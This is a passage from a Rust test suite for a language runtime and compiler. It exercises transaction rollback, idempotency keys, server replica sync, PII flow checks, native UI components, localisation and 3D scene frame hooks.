        Options { server: true, render: false, ..Options::new(1.0, 2) },
    )
    .unwrap()
    .0;
    let m_out = mrt.handle(2.0, Input::Call { object: "BoxObj/a".into(), method: "touchTwoAndWait".into(), args: vec![], reply: Some(1), call: Some("m1".into()), caller: who("alice", &[]) });
    assert!(m_out.iter().any(|o| matches!(o, Output::Reply { reply: 1, status: Some(503), .. })), "{m_out:?}");
    assert!(!m_out.iter().any(|o| matches!(o, Output::Changed { .. })), "uncommitted Changed must be dropped: {m_out:?}");
    assert!(!m_out.iter().any(|o| matches!(o, Output::Error { .. })), "reply.is_some() 503 must not also emit Output::Error: {m_out:?}");
    assert_eq!(state(&mut mrt, 3.0, "BoxObj/a")["v"], json!(0), "earlier saved object A must be reverted in memory");
    assert!(!multi_store.0.borrow().data.contains_key("BoxObj/a"), "earlier saved new object A must be removed from disk");
    assert!(mrt.changed_unless(&["BoxObj/a".into()], |_, _| false).is_empty(), "rolled-back object A must have seq restored so it is not broadcast");
    // reply.is_none() emits exactly ONE Output::Error (the specific save error, no duplicate).
    let m_noreply = mrt.handle(4.0, Input::Call { object: "BoxObj/a".into(), method: "touchTwoAndWait".into(), args: vec![], reply: None, call: None, caller: who("alice", &[]) });
    assert_eq!(m_noreply.iter().filter(|o| matches!(o, Output::Error { .. })).count(), 1, "reply.is_none() must emit exactly 1 Output::Error: {m_noreply:?}");
    assert!(!m_noreply.iter().any(|o| matches!(o, Output::Changed { .. })), "{m_noreply:?}");

    // IK-2: same-fiber cross-object method calls scope `crypto.idempotencyKey` by innermost `this`.
    let cross_src = r#"
@server @read("anyone") object Item {
  @allow("anyone") reserve(): string { return crypto.idempotencyKey("reserve") }
}
@server @read("anyone") object Cart {
  @allow("anyone") checkout(): string[] {
    return [Item.get("sku-1").reserve(), Item.get("sku-2").reserve()]
  }
  @allow("anyone") dupSameItem(): string[] {
    return [Item.get("sku-1").reserve(), Item.get("sku-1").reserve()]
  }
}
"#;
    let cross_store = Shared::default();
    let mut crt = Runtime::boot(compile(cross_src).unwrap(), Box::new(cross_store.clone()), Options { server: true, render: false, ..Options::new(1.0, 2) }).unwrap().0;
    let c_out1 = crt.handle(2.0, Input::Call { object: "Cart/c1".into(), method: "checkout".into(), args: vec![], reply: Some(1), call: Some("co-1".into()), caller: who("alice", &[]) });
    let keys1 = c_out1.iter().find_map(|o| match o { Output::Reply { ok: Some(Json::Array(a)), .. } => Some(a.clone()), _ => None }).unwrap_or_else(|| panic!("expected two keys, got {c_out1:?}"));
    assert_eq!(keys1.len(), 2);
    assert_ne!(keys1[0], keys1[1], "distinct objects on same fiber must derive distinct keys");
    // Crash & replay same entry object + call_id on fresh runtime sharing `tj:secret` -> identical keys!
    let mut crt2 = Runtime::boot(compile(cross_src).unwrap(), Box::new(cross_store.0.borrow().clone()), Options { server: true, render: false, ..Options::new(3.0, 9) }).unwrap().0;
    let c_out2 = crt2.handle(4.0, Input::Call { object: "Cart/c1".into(), method: "checkout".into(), args: vec![], reply: Some(1), call: Some("co-1".into()), caller: who("alice", &[]) });
    let keys2 = c_out2.iter().find_map(|o| match o { Output::Reply { ok: Some(Json::Array(a)), .. } => Some(a.clone()), _ => None }).unwrap();
    assert_eq!(keys1, keys2, "same entry object + call_id must derive identical cross-object keys");
    // IK-8: DIFFERENT entry object `Cart/c2` with the SAME `call_id: "co-1"` calling the SAME
    // `Item/sku-1.reserve()` must derive DIFFERENT keys (no cross-entry-object collision)!
    let c_out_other = crt2.handle(4.5, Input::Call { object: "Cart/c2".into(), method: "checkout".into(), args: vec![], reply: Some(2), call: Some("co-1".into()), caller: who("alice", &[]) });
    let keys_other = c_out_other.iter().find_map(|o| match o { Output::Reply { ok: Some(Json::Array(a)), .. } => Some(a.clone()), _ => None }).unwrap();
    assert_ne!(keys1[0], keys_other[0], "Cart/c1 and Cart/c2 with same call_id must not collide on shared Item/sku-1");
    assert_ne!(keys1[1], keys_other[1], "Cart/c1 and Cart/c2 with same call_id must not collide on shared Item/sku-2");
    // Same object + same label twice in one fiber STILL fails fast!
    let c_dup = crt.handle(5.0, Input::Call { object: "Cart/c1".into(), method: "dupSameItem".into(), args: vec![], reply: Some(2), call: Some("co-2".into()), caller: who("alice", &[]) });
    assert!(c_dup.iter().any(|o| matches!(o, Output::Reply { reply: 2, error: Some(e), .. } if e.contains("already called in this call"))), "{c_dup:?}");
}

#[test]
fn server_to_server_replicas_use_outbox_sync_and_skip_local_privacy() {
    let src = r#"
@server @read("anyone") object Stock {
  @pii("other", "ops") note: string = ""
  count: number = 0
  @allow("anyone") reserve(n: number): number {
    this.count -= n
    return this.count
  }
}
@server @read("anyone") object Order {
  bought: number = 0
  @allow("anyone") async buy(sku: string, n: number): number {
    const left = await Stock.get(sku).reserve(n)
    this.bought += n
    return left
  }
  @allow("anyone") stockCount(sku: string): number {
    return Stock.get(sku).count
  }
  @allow("anyone") stockIds(): string[] {
    return Stock.all().map((s) => s.id)
  }
}
object LocalOnly { x: number = 0 }
"#;
    // Unknown or non-@server remote_classes fail closed at boot.
    assert!(Runtime::boot(compile(src).unwrap(), Box::new(MemStore::default()), Options { server: true, render: false, remote_classes: vec!["NoSuch".into()], ..Options::new(1.0, 7) }).is_err());
    assert!(Runtime::boot(compile(src).unwrap(), Box::new(MemStore::default()), Options { server: true, render: false, remote_classes: vec!["LocalOnly".into()], ..Options::new(1.0, 7) }).is_err());

    let store = Shared::default();
    let boot_b = |now: f64| {
        let mut rt = Runtime::boot(
            compile(src).unwrap(),
            Box::new(store.clone()),
            Options { server: true, render: false, remote_classes: vec!["Stock".into()], ..Options::new(now, 7) },
        )
        .unwrap()
        .0;
        let ent = rt.handle(now, Input::Entropy { bytes: "aa".repeat(32) });
        (rt, ent)
    };
    let (mut rt, _) = boot_b(10.0);

    // Direct call to a remote class on Server B is refused (with or without Idempotency-Key).
    let ref_direct = rt.handle(11.0, Input::Call { object: "Stock/sku-1".into(), method: "reserve".into(), args: vec![json!(1)], reply: Some(1), call: Some("k-rem".into()), caller: who("alice", &[]) });
    assert!(ref_direct.iter().any(|o| matches!(o, Output::Reply { reply: 1, error: Some(e), .. } if e.contains("lives on another server"))), "{ref_direct:?}");

    // Calling Stock.get("sku-1").reserve(2) from local Order/o1 emits Subscribe + Effect::Call with Idempotency-Key.
    let out1 = rt.handle(12.0, Input::Call { object: "Order/o1".into(), method: "buy".into(), args: vec![json!("sku-1"), json!(2)], reply: Some(2), call: None, caller: who("alice", &[]) });
    assert!(out1.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Stock/sku-1")), "{out1:?}");
    let (eff1, call_id1) = out1
        .iter()
        .find_map(|o| match o {
            Output::Effect { id, effect: Effect::Call { object, method, args, call } } if object == "Stock/sku-1" && method == "reserve" && *args == vec![json!(2)] => Some((*id, call.clone())),
            _ => None,
        })
        .expect("expected Effect::Call to Stock/sku-1.reserve");

    // Transient failure (`unreachable: true`) stays in outbox; `Input::Online` retries with the SAME call id!
    let _ = rt.handle(13.0, Input::EffectDone { id: eff1, ok: None, error: Some("down".into()), field: None, unreachable: true });
    let retry_out = rt.handle(14.0, Input::Online);
    let (eff2, call_id2) = retry_out
        .iter()
        .find_map(|o| match o {
            Output::Effect { id, effect: Effect::Call { call, .. } } => Some((*id, call.clone())),
            _ => None,
        })
        .expect("Online must retry pending remote call");
    assert_eq!(call_id1, call_id2, "retries must reuse the exact Idempotency-Key");

    // Complete remote call -> Order/o1 finishes and persists bought = 2.
    let done_out = rt.handle(15.0, Input::EffectDone { id: eff2, ok: Some(json!(3)), error: None, field: None, unreachable: false });
    assert!(done_out.iter().any(|o| matches!(o, Output::Reply { reply: 2, ok: Some(v), .. } if *v == json!(3))), "{done_out:?}");

    // `Input::Sync` updates replica state without emitting local `Output::Changed` (no foreign seq leakage!).
    let sync_out = rt.handle(16.0, Input::Sync { object: "Stock/sku-1".into(), state: json!({ "count": 3, "note": "secret" }), seq: Some(999) });
    assert!(!sync_out.iter().any(|o| matches!(o, Output::Changed { .. })), "remote replica sync must not emit local server Output::Changed: {sync_out:?}");
    assert_eq!(call_as(&mut rt, 17.0, "Order/o1", "stockCount", json!(["sku-1"]), who("alice", &[])).unwrap(), json!(3));

    // `Stock.all()` subscribes to `Stock/*` and returns synced replicas.
    let all_out = rt.handle(18.0, Input::Call { object: "Order/o1".into(), method: "stockIds".into(), args: vec![], reply: Some(3), call: None, caller: who("alice", &[]) });
    assert!(all_out.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Stock/*")), "{all_out:?}");
    assert!(all_out.iter().any(|o| matches!(o, Output::Reply { reply: 3, ok: Some(v), .. } if *v == json!(["sku-1"]))), "{all_out:?}");

    // Server privacy export/erase skips remote replicas owned by another server.
    let _ = rt.handle(19.0, Input::Sync { object: "Stock/user:alice".into(), state: json!({ "count": 1, "note": "from-remote" }), seq: Some(1000) });
    assert_eq!(rt.export_subject("user:alice").unwrap(), json!({}));

    // Durable outbox survives server restart and releases automatically on boot Entropy!
    let out_pending = rt.handle(20.0, Input::Call { object: "Order/o1".into(), method: "buy".into(), args: vec![json!("sku-1"), json!(1)], reply: Some(4), call: None, caller: who("alice", &[]) });
    let pending_call_id = out_pending.iter().find_map(|o| match o { Output::Effect { effect: Effect::Call { call, .. }, .. } => Some(call.clone()), _ => None }).unwrap();
    drop(rt);
    let (mut rt2, boot_ent_out) = boot_b(25.0);
    assert!(boot_ent_out.iter().any(|o| matches!(o, Output::Effect { effect: Effect::Call { call, .. }, .. } if *call == pending_call_id)), "server restart must resume pending remote outbox calls on boot: {boot_ent_out:?}");

    // C-050.2: external `Input::Get`, `may_read`, `changed_since`, and `invoke()` refuse remote
    // classes BEFORE `resolve_object` (never emitting `Output::Subscribe` for attacker-chosen IDs).
    let get_ref = rt2.handle(26.0, Input::Get { object: "Stock/attacker-99".into(), reply: Some(5), caller: who("alice", &[]) });
    assert!(get_ref.iter().any(|o| matches!(o, Output::Reply { reply: 5, status: Some(400), error: Some(e), .. } if e.contains("lives on another server"))), "{get_ref:?}");
    assert!(!get_ref.iter().any(|o| matches!(o, Output::Subscribe { .. })), "rejected Get must never emit Subscribe: {get_ref:?}");
    assert!(rt2.may_read("Stock/attacker-99", &Caller::Remote { id: "alice".into(), roles: vec![] }).is_err());
    assert!(rt2.changed_unless(&["Stock/sku-1".into(), "Stock/*".into()], |_, _| false).is_empty());

    // C-050.10: `check_invariants()` skips remote replicas during shadow-boot reload.
    let inv_src = r#"
@server @read("anyone") object RemoteInv {
  n: number = 0
  @invariant mustBePositive(): boolean { return this.n > 0 }
}
"#;
    let mut irt = Runtime::boot(
        compile(inv_src).unwrap(),
        Box::new(MemStore::default()),
        Options { server: true, render: false, remote_classes: vec!["RemoteInv".into()], ..Options::new(1.0, 2) },
    )
    .unwrap()
    .0;
    let _ = irt.handle(2.0, Input::Sync { object: "RemoteInv/r1".into(), state: json!({ "n": 0 }), seq: Some(1) });
    assert_eq!(irt.check_invariants().unwrap(), 0, "check_invariants must skip remote replicas");

    // C-050.6: `check_remote_flows` blocks unrevealed `@pii` passed to a remote class stub,
    // and `facts_with_remotes` records a Transfer to the remote host when `reveal()` is used!
    let pii_remote_bad = r#"
@server @read("service") object RemoteBilling {
  @allow("service") charge(email: string): boolean { return true }
}
@server @read("owner") object Account {
  @pii("contact", "billing") email: string = ""
  @allow("owner") async bill(): boolean {
    return await RemoteBilling.get("b1").charge(this.email)
  }
}
"#;
    let mut rem_dests = std::collections::HashMap::new();
    rem_dests.insert(
        "RemoteBilling".to_string(),
        vec![
            tj_core::Destination::Host("billing-eu.example.com".into()),
            tj_core::Destination::Host("billing-ksa.example.com".into()),
        ],
    );
    let errs = tj_core::check_remote_flows(pii_remote_bad, &rem_dests);
    assert!(!errs.is_empty(), "unrevealed @pii passed to remote stub must be caught");
    let pii_remote_ok = pii_remote_bad.replace("this.email", "reveal(this.email, \"billing\")");
    assert!(tj_core::check_remote_flows(&pii_remote_ok, &rem_dests).is_empty());
    let f = tj_core::facts_with_remotes(&pii_remote_ok, &rem_dests);
    assert!(
        f.transfers.iter().any(|t| t.to == tj_core::Destination::Host("billing-eu.example.com".into()) && t.fields.contains(&"Account.email".to_string())),
        "remote transfer to first shard must be recorded: {:?}",
        f.transfers
    );
    assert!(
        f.transfers.iter().any(|t| t.to == tj_core::Destination::Host("billing-ksa.example.com".into()) && t.fields.contains(&"Account.email".to_string())),
        "remote transfer to second shard must be recorded: {:?}",
        f.transfers
    );
}

#[test]
fn custom_native_components_and_ui_catalog_additions_work_end_to_end() {
    let src = r##"
object UiState {
  tab: string = "map"
  selected: string = ""
  pages: number = 1
  dark: boolean = true
  setTab(v: string) { this.tab = v }
  pick(id: string) { this.selected = id }
  more() { this.pages += 1 }
}

function MapView(props: { lat: number, lng: number, label: string, onSelect: (id: string) => void }) {
  return <Native name="MapView" id="map" lat={props.lat} lng={props.lng} label={props.label} height={240} onSelect={props.onSelect} />
}

function App() {
  const s = UiState.get("main")
  return (
    <Theme mode={s.dark ? "dark" : "light"} accent="#2563eb" surface="#111827" muted="#9ca3af">
      <Tabs id="tabs" items={[{ value: "map", label: "Map" }, { value: "list", label: "List" }]} value={s.tab} onChange={v => s.setTab(v)} />
      <Row gap={8}>
        <Icon id="ico" name="check" size={20} color="#16a34a" label="Ready" />
        <Text id="picked">{s.selected}</Text>
      </Row>
      {s.tab === "map"
        ? <MapView lat={51.5} lng={-0.1} label="London map" onSelect={id => s.pick(id)} />
        : <List id="feed" itemHeight={56} onEndReached={() => s.more()}>
            <Text>{"page " + s.pages}</Text>
          </List>}
    </Theme>
  )
}
"##;
    let prog = compile(src).expect("should compile cleanly");
    let (mut rt, boot_out) = Runtime::boot(prog, Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();

    // Verify PatchOp::Create emitted `kind: "MapView"` with `name` stripped and custom props/events intact.
    let ops: Vec<&tj_core::PatchOp> = boot_out.iter().flat_map(|o| match o { Output::Patch { ops } => ops.iter().collect(), _ => vec![] }).collect();
    let map_create = ops.iter().find(|op| matches!(op, tj_core::PatchOp::Create { kind, .. } if kind == "MapView")).expect("MapView create patch");
    if let tj_core::PatchOp::Create { props, events, .. } = map_create {
        assert!(!props.contains_key("name"), "Native `name` prop must become kind, not stay in props");
        assert_eq!(props.get("lat"), Some(&json!(51.5)));
        assert_eq!(props.get("lng"), Some(&json!(-0.1)));
        assert_eq!(props.get("label"), Some(&json!("London map")));
        assert_eq!(events, &vec!["onSelect".to_string()]);
    }

    // Fire custom native event `onSelect` through the standard UI input protocol.
    let out = rt.handle(2.0, Input::Ui { target: Target::Id { id: "map".into() }, event: "onSelect".into(), value: json!("pin-42"), reply: Some(1) });
    assert!(reply(&out).is_ok(), "{out:?}");
    assert_eq!(state(&mut rt, 2.0, "UiState/main")["selected"], json!("pin-42"));

    // Switch tab via `<Tabs onChange>`, swapping `<Native name="MapView">` for `<List>`.
    let out = rt.handle(3.0, Input::Ui { target: Target::Id { id: "tabs".into() }, event: "onChange".into(), value: json!("list"), reply: Some(2) });
    assert!(reply(&out).is_ok(), "{out:?}");
    let switch_ops: Vec<&tj_core::PatchOp> = out.iter().flat_map(|o| match o { Output::Patch { ops } => ops.iter().collect(), _ => vec![] }).collect();
    assert!(switch_ops.iter().any(|op| matches!(op, tj_core::PatchOp::Create { kind, .. } if kind == "List")), "{switch_ops:?}");

    // Fire `<List onEndReached>` and verify state advances.
    let out = rt.handle(4.0, Input::Ui { target: Target::Id { id: "feed".into() }, event: "onEndReached".into(), value: Json::Null, reply: Some(3) });
    assert!(reply(&out).is_ok(), "{out:?}");
    assert_eq!(state(&mut rt, 4.0, "UiState/main")["pages"], json!(2));

    // Native container keeps its own `label` instead of forwarding it to an inner Input.
    let container_src = r#"
function App() {
  return <Native name="CardFrame" id="card" label="Card box"><Input id="inp" value="" /></Native>
}
"#;
    let (crt, _) = Runtime::boot(compile(container_src).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    let tree = crt.inspect()["tree"].clone();
    assert_eq!(tree[0]["kind"], json!("CardFrame"));
    assert_eq!(tree[0]["props"]["label"], json!("Card box"));

    // Compile-time & type-check validation for `<Native>`.
    assert!(errors("function App() { return <Native /> }").contains("requires a 'name' prop"));
    assert!(errors("function App() { return <Native name=\"Button\" /> }").contains("built-in component"));
    assert!(errors("function App() { return <Native name=\"mapView\" /> }").contains("invalid component name"));
    assert!(errors("function App() { return <Native name={123} /> }").contains("expects a string"));
    assert!(errors("function App() { return <Native name=\"MapView\" onSelect={42} /> }").contains("expects a function"));

    // Runtime validation for dynamic invalid `<Native name={...} />`.
    let dyn_bad = r#"
function App() {
  const n = "bad"
  return <Native name={n} />
}
"#;
    let (_, bad_out) = Runtime::boot(compile(dyn_bad).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    assert!(bad_out.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("invalid component name"))), "{bad_out:?}");
}

#[test]
fn translations_locales_plurals_format_and_aot_roundtrip() {
    let en = r#"{
  "title": "Tasks",
  "hello": "Hello {name}",
  "tasks.remaining": {
    "zero": "All done",
    "one": "1 task left",
    "other": "{count} tasks left"
  }
}"#;
    let ar = r#"{
  "title": "المهام",
  "tasks.remaining": {
    "zero": "لا مهام",
    "one": "مهمة واحدة",
    "two": "مهمتان",
    "few": "{count} مهام",
    "many": "{count} مهمة",
    "other": "{count} مهمة"
  }
}"#;
    let app = r#"
object Board {
  n: number = 2
  set(v: number) { this.n = v }
}
function App() {
  const b = Board.get("main")
  return (
    <Column padding={16} gap={8}>
      <Text id="title">{t("title")}</Text>
      <Text id="hi">{t("hello", { name: "Ana" })}</Text>
      <Text id="rem">{t("tasks.remaining", { count: b.n })}</Text>
      <Format id="price" value={19.99} kind="currency" currency="USD" />
    </Column>
  )
}
"#;
    let bundle = tj_core::modules::bundle(&[
        ("app.tj".into(), app.into()),
        ("locales/en.json".into(), en.into()),
        ("locales/ar.json".into(), ar.into()),
    ]);

    // Compile + round-trip through AOT bytecode to confirm locales survive `tj build`.
    let prog = compile(&bundle).expect("valid i18n app compiles");
    let warnings = prog.locales.warnings();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("missing key 'hello'"));

    let tjb = tj_core::vm::bytecode::encode_bundle(&prog).expect("encodes to .tjb");
    let loaded = tj_core::load(&tjb).expect("decodes .tjb with locales");
    let (mut rt, _) = Runtime::boot(loaded, Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();

    // Default English locale
    let snap = rt.inspect();
    assert_eq!(snap["locale"], json!("en"));
    let tree_str = snap["tree"].to_string();
    assert!(tree_str.contains("Tasks") && tree_str.contains("Hello Ana") && tree_str.contains("2 tasks left"), "{tree_str}");
    assert!(tree_str.contains("\"kind\":\"Format\"") && tree_str.contains("\"currency\":\"USD\""), "{tree_str}");

    // Switch to Arabic (ar-SA falls back to ar, missing "hello" falls back to base "en")
    let out = rt.handle(2.0, Input::Locale { locale: "ar-SA".into() });
    assert!(out.iter().any(|o| matches!(o, Output::Patch { .. })), "switching locale must re-render");
    let snap = rt.inspect();
    assert_eq!(snap["locale"], json!("ar-SA"));
    let tree_str = snap["tree"].to_string();
    assert!(tree_str.contains("المهام") && tree_str.contains("Hello Ana") && tree_str.contains("مهمتان"), "{tree_str}");

    // Switch to pseudo-locale
    rt.handle(3.0, Input::Locale { locale: "pseudo".into() });
    let pseudo_tree = rt.inspect()["tree"].to_string();
    assert!(pseudo_tree.contains("Ana") && pseudo_tree.contains('['), "{pseudo_tree}");

    // Compile-time checks: unknown key, missing placeholder, unknown placeholder, non-numeric count, extra params
    let bad = |code: &str| {
        let b = tj_core::modules::bundle(&[("app.tj".into(), code.into()), ("locales/en.json".into(), en.into())]);
        errors(&b)
    };
    assert!(bad(r#"function App() { return <Text>{t("titel")}</Text> }"#).contains("unknown translation key 'titel'"));
    assert!(bad(r#"function App() { return <Text>{t("hello")}</Text> }"#).contains("requires parameters: name"));
    assert!(bad(r#"function App() { return <Text>{t("hello", { who: "Ana" })}</Text> }"#).contains("missing placeholder 'name'"));
    assert!(bad(r#"function App() { return <Text>{t("hello", { name: "Ana", extra: 1 })}</Text> }"#).contains("unknown placeholder 'extra'"));
    assert!(bad(r#"function App() { return <Text>{t("tasks.remaining", { count: "two" })}</Text> }"#).contains("numeric 'count'"));
    assert!(bad(r#"function App() { return <Text>{t("title", { x: 1 })}</Text> }"#).contains("takes no placeholders"));

    // Critic 053 carryover (NC-2) + Critic 056 (C-056.7): @pii passed into any <Native> prop
    // including `id` requires reveal() with a declared purpose.
    let native_pii = r#"
@server @read("owner") object Profile {
  @pii("contact", "support") email: string = ""
}
function App() {
  const p = Profile.get(caller.id)
  return <Native name="MapView" userEmail={p.email} />
}
"#;
    assert!(errors(native_pii).contains("custom <Native> view"));
    let native_id_pii = r#"
@server @read("owner") object Profile {
  @pii("contact", "support") email: string = ""
}
function App() {
  const p = Profile.get(caller.id)
  return <Native name="MapView" id={p.email} />
}
"#;
    assert!(errors(native_id_pii).contains("custom <Native> view"));

    // Critic 056 (C-056.2): Input::Locale invalidates Taffy's leaf measurement cache so `<Format>`
    // is re-measured on Android/iOS even when node id & props are unchanged.
    struct CountingMeasure(std::rc::Rc<std::cell::Cell<usize>>);
    impl tj_core::ui::layout::Measure for CountingMeasure {
        fn measure(&mut self, _node: u32, _max_width: Option<f32>) -> (f32, f32) {
            let n = self.0.get() + 1;
            self.0.set(n);
            (60.0 + (n as f32) * 10.0, 20.0)
        }
    }
    let fmt_src = r#"function App() { return <Column><Format id="p" value={1234.5} kind="currency" currency="USD" /></Column> }"#;
    let (mut lrt, _) = Runtime::boot(compile(fmt_src).unwrap(), Box::new(MemStore::default()), Options::new(1.0, 1)).unwrap();
    let calls = std::rc::Rc::new(std::cell::Cell::new(0));
    lrt.set_measure(Box::new(CountingMeasure(calls.clone())));
    let _ = lrt.handle(1.0, Input::Layout { width: 390.0, height: 844.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let after_first = calls.get();
    assert!(after_first > 0);
    // Same locale -> cached (no new measure calls).
    let _ = lrt.handle(2.0, Input::Layout { width: 390.0, height: 844.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert_eq!(calls.get(), after_first);
    // Switching locale invalidates cache -> `<Format>` is re-measured.
    let _ = lrt.handle(3.0, Input::Locale { locale: "de-DE".into() });
    let _ = lrt.handle(4.0, Input::Layout { width: 390.0, height: 844.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    assert!(calls.get() > after_first, "locale change must invalidate layout measurement cache");
}

#[test]
fn scene_3d_catalog_frame_hook_math_trig_layout_and_aot_roundtrip() {
    let src = r##"
object Anim {
  angle: number = 0
  steps: number = 0
  @invariant bounded(): boolean { return this.angle >= 0 }
  @frame step(dt: number) {
    this.angle += dt * 2
    this.steps += 1
  }
  @frame count() {
    this.steps += 10
  }
  breakIt() { this.angle = -1 }
  trig(): number {
    return Math.round((Math.sin(0) + Math.cos(0) + Math.tan(0) + Math.atan2(0, 1)) * 100) / 100
  }
}

function App() {
  const a = Anim.get("main")
  return <Column padding={10}>
    <Text id="lbl">{a.steps}</Text>
    <Scene id="sc" clear="#0f172a" ambient={0.25} height={240}>
      <Camera position={[0, 2, 5]} target={[0, 0, 0]} fov={45} />
      <Light kind="directional" direction={[0, -1, -1]} color="#ffffff" intensity={1} />
      <Mesh id="box" geometry="box" rotation={[0, a.angle, 0]} color="#ef4444" onPress={() => a.breakIt()} />
    </Scene>
  </Column>
}
"##;
    let prog = compile(src).expect("3d scene compiles");
    assert!(prog.uses_scene());
    assert!(prog.has_frame());

    // Round-trip through AOT `.tjb` binary format (TJB v3) and verify `uses_scene`/`has_frame` survive.
    let bytes = prog.to_bytes().expect("encode tjb");
    let decoded = tj_core::vm::program::Program::from_bytes(&bytes).expect("decode tjb");
    assert!(decoded.uses_scene());
    assert!(decoded.has_frame());

    let (mut rt, boot_out) = Runtime::boot(decoded, Box::new(MemStore::default()), Options::new(1000.0, 1)).expect("boot");
    assert!(boot_out.iter().any(|o| matches!(o, Output::Patch { ops } if ops.iter().any(|op| matches!(op, tj_core::PatchOp::Create { kind, .. } if kind == "Scene")))));

    // Trig builtins work accurately.
    let trig_out = rt.handle(1001.0, Input::Call { object: "Anim/main".into(), method: "trig".into(), args: vec![], reply: Some(1), call: None, caller: None });
    assert_eq!(reply(&trig_out).unwrap(), json!(1));

    // Layout treats `<Scene>` as a 2D leaf box and does not lay out its 3D children (`Mesh`, `Camera`, `Light`).
    struct FixedMeasure;
    impl tj_core::ui::layout::Measure for FixedMeasure {
        fn measure(&mut self, _node: u32, max_width: Option<f32>) -> (f32, f32) {
            (max_width.unwrap_or(100.0), 30.0)
        }
    }
    rt.set_measure(Box::new(FixedMeasure));
    let layout_out = rt.handle(1002.0, Input::Layout { width: 320.0, height: 480.0, rtl: false, dark: None, reduced_motion: None, text_scale: None });
    let frames: Vec<_> = layout_out
        .iter()
        .filter_map(|o| match o {
            Output::Frames { frames } => Some(frames.as_slice()),
            _ => None,
        })
        .flatten()
        .collect();
    // Only Column, Text, Scene get 2D frames (3 nodes), NOT Camera/Light/Mesh!
    assert_eq!(frames.len(), 3, "expected 3 2D frames (Column, Text, Scene), got {frames:?}");
    assert!(frames.iter().any(|f| (f.h - 240.0).abs() < 0.5), "Scene respects explicit height=240: {frames:?}");

    // `Input::Frame` runs both 1-arg and 0-arg `@frame` hooks and emits updated patches.
    let frame_out = rt.handle(1016.0, Input::Frame { dt: 0.5 });
    assert_eq!(state(&mut rt, 1016.0, "Anim/main")["angle"], json!(1));
    assert_eq!(state(&mut rt, 1016.0, "Anim/main")["steps"], json!(11));
    assert!(frame_out.iter().any(|o| matches!(o, Output::Patch { ops } if !ops.is_empty())));

    // Negative, NaN, and Infinite dt are rejected cleanly without mutating state.
    for bad_dt in [-0.1, f64::NAN, f64::INFINITY] {
        let bad_out = rt.handle(1017.0, Input::Frame { dt: bad_dt });
        assert!(bad_out.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("finite non-negative"))));
    }
    assert_eq!(state(&mut rt, 1017.0, "Anim/main")["steps"], json!(11));

    // `@invariant` rollback during `@frame`, `this.delete()` during `@frame`, multi-object deterministic ordering, and server no-op.
    let edge_src = r##"
object Log {
  entries: string[] = []
  push(s: string) { this.entries.push(s) }
}
object Mover {
  x: number = 0
  failNext: boolean = false
  dieNext: boolean = false
  @invariant nonNeg(): boolean { return this.x >= 0 }
  @frame step(dt: number) {
    Log.get("main").push(this.id)
    if (this.dieNext) {
      this.delete()
      return
    }
    if (this.failNext) {
      this.x = -5
      return
    }
    this.x += dt
  }
  armFail() { this.failNext = true }
  armDie() { this.dieNext = true }
}
"##;
    let edge_prog = compile(edge_src).expect("edge compiles");
    let (mut ert, _) = Runtime::boot(edge_prog, Box::new(MemStore::default()), Options::new(1000.0, 1)).expect("boot");
    let _ = ert.handle(1001.0, Input::Get { object: "Mover/b".into(), reply: Some(1), caller: None });
    let _ = ert.handle(1002.0, Input::Get { object: "Mover/a".into(), reply: Some(2), caller: None });
    let _ = ert.handle(1003.0, Input::Frame { dt: 1.0 });
    assert_eq!(state(&mut ert, 1004.0, "Log/main")["entries"], json!(["a", "b"]), "deterministic id order");
    assert_eq!(state(&mut ert, 1004.0, "Mover/a")["x"], json!(1));
    // Trigger invariant failure on Mover/a during @frame -> atomic rollback leaves x unchanged!
    let _ = ert.handle(1005.0, Input::Call { object: "Mover/a".into(), method: "armFail".into(), args: vec![], reply: Some(3), call: None, caller: None });
    let inv_out = ert.handle(1006.0, Input::Frame { dt: 1.0 });
    assert!(inv_out.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("invariant"))));
    assert_eq!(state(&mut ert, 1007.0, "Mover/a")["x"], json!(1), "failed @frame rolled back");
    // Delete Mover/b during @frame -> subsequent frames skip it cleanly.
    let _ = ert.handle(1008.0, Input::Call { object: "Mover/b".into(), method: "armDie".into(), args: vec![], reply: Some(4), call: None, caller: None });
    let _ = ert.handle(1009.0, Input::Frame { dt: 1.0 });
    let _ = ert.handle(1010.0, Input::Frame { dt: 1.0 });
    let entries = state(&mut ert, 1011.0, "Log/main")["entries"].as_array().unwrap().clone();
    assert_eq!(entries.iter().filter(|e| e.as_str() == Some("b")).count(), 3, "deleted Mover/b stops running @frame");

    // Server runtimes ignore Input::Frame cleanly.
    let srv_prog = compile(edge_src).unwrap();
    let (mut srt, _) = Runtime::boot(srv_prog, Box::new(MemStore::default()), Options { server: true, ..Options::new(1000.0, 1) }).unwrap();
    let _ = srt.handle(1001.0, Input::Get { object: "Mover/a".into(), reply: Some(1), caller: Some(Caller::trusted()) });
    let _ = srt.handle(1002.0, Input::Frame { dt: 1.0 });
    let got = srt.handle(1003.0, Input::Get { object: "Mover/a".into(), reply: Some(2), caller: Some(Caller::trusted()) });
    assert_eq!(reply(&got).unwrap()["x"], json!(0));

    // Compile-time & type-check rejections for `@frame`.
    assert!(errors("@server @read(\"anyone\") object S { @frame f(dt: number) {} }").contains("@server"));
    assert!(errors("object A { @frame f(a: number, b: number) {} }").contains("at most one parameter"));
    assert!(errors("object A { @frame f(dt: string) {} }").contains("must accept number"));
    assert!(errors("object A { @frame(\"1s\") f() {} }").contains("takes no arguments"));
    assert!(errors("object A { @frame async f() { await fetch(\"https://example.com\") } }").contains("await"));
    assert!(errors("object A { @frame @every(\"1s\") f() {} }").contains("cannot also have"));
    assert!(errors("object A { @frame @invariant f(): boolean { return true } }").contains("cannot also have"));
}

#[test]
fn prefix_topic_streams_subscribe_filter_and_enforce_access() {
    let src = r#"
@server @read("anyone") object Note {
  text: string = ""
  @read("staff") internalNote: string = ""
  @allow("anyone") set(text: string, note: string) {
